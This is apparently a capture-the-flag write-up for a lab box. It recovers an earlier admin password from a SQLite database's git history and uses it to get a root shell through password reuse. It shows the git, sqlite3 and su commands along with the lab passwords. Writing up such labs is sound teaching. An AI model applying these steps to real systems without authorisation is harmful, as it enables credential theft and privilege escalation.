* **Difficulty**: Medium
* **Categories**: Git
* **Description**: The .git repository in the app directory contains sensitive data that was "removed" but is still recoverable using git history.
* **Author**: malwaredetective

After logging in, we notice the `run-scanner` file within our home directory is a symlink referencing: `/opt/simple-vuln-scanner/main.py`.

```bash
hacker@root-crawler-level-19:~$ ls -la | grep run-scanner
lrwxrwxrwx 1 root   root     32 Jun 22 02:14 run-scanner -> /opt/simple-vuln-scanner/main.py
```

When attempting to run the script, we notice that it appears to pull credentials from a database before generating an error.

```
hacker@root-crawler-level-19:~$ ./run-scanner
Starting simple-vuln-scanner...
[*] Retrieved admin password from DB.
Could not connect to http://root-crawler-level-19.local/admin: HTTPConnectionPool(host='root-crawler-level-19.local', port=80)
```

Navigating to the directory to examine further, we discover that it's a `.git` repository.

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ ls -la
total 44
drwxr-xr-x 1 hacker hacker  4096 Jun 22 02:14 .
drwxr-xr-x 1 root   root    4096 Jun 22 02:14 ..
drwxr-xr-x 8 hacker hacker  4096 Jun 22 02:14 .git
-rw-r--r-- 1 hacker hacker   270 Jun 22 02:14 README.md
-rw-r--r-- 1 hacker hacker    20 Jun 22 02:14 config.yaml
-rw-r--r-- 1 hacker hacker 12288 Jun 22 02:14 credentials.db
-rwxr-xr-x 1 hacker hacker  1560 Jun 22 02:14 main.py
```

Within `main.py`, we see a function that attempts to query credentials from `credentials.db`. 

```python
#!/usr/bin/env python3
import sqlite3
import base64
import requests

def get_admin_password():
    try:
        conn = sqlite3.connect('/opt/simple-vuln-scanner/credentials.db')
        c = conn.cursor()
        c.execute('SELECT password FROM users WHERE username="admin"')
        pw = c.fetchone()
        conn.close()
        if pw:
            return pw[0]
        else:
            print("Admin user not found in DB.")
            return None
    except Exception as e:
        print(f"Error querying database: {e}")
        return None
<SNIPPED>
```

We can confirm that SQLite3 is installed and attempt to enumerate the database manually. After connecting to the database with SQLite, we can copy the query we saw in the Python script. 

```
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ which sqlite3
/usr/bin/sqlite3
```

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ sqlite3 credentials.db
SQLite version 3.45.1 2024-01-30 16:01:20
Enter ".help" for usage hints.
sqlite> SELECT * FROM users;
admin|letitSNOWletitSNOW25
.exit
```

We try our newly discovered credentials against the root user, but fail. Since this is a `.git` repo, let's check for previous commits. We can use `git log --oneline` to display the comments appended to previous commits.

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ git log --oneline
e2d83fe (HEAD -> master) Reset the password for security concerns. Password re-use is a common mistake and I have to be better at always using the same password for everything.
317fb79 Added SQLite DB with administrative credentials
540867c Initial commit: project files
```

The comments suggest that the database credentials were modified because of a potential security risk. We can review the contents of the previous commit by running `git checkout [ID]`. In this case, we are going to checkout a previous commit and focus on the contents of a specific file: `git checkout 317fb79 credentials.db`.

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ git checkout 317fb79 credentials.db
Updated 1 path from 313c34b
```

Let's enumerate the database with SQLite again, but this time we are going to try using a bash one-liner to pass our query directly to the database.

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ sqlite3 credentials.db 'SELECT * FROM users;'
admin|onePASSWORDtoRULEthemALL!
```

We discover a new set of credentials: `root:onePASSWORDtoRULEthemALL!`, which allow us to log into to box as root!

```bash
hacker@root-crawler-level-19:/opt/simple-vuln-scanner$ su root
Password:
root@root-crawler-level-19:/opt/simple-vuln-scanner# id
uid=0(root) gid=0(root) groups=0(root)
```


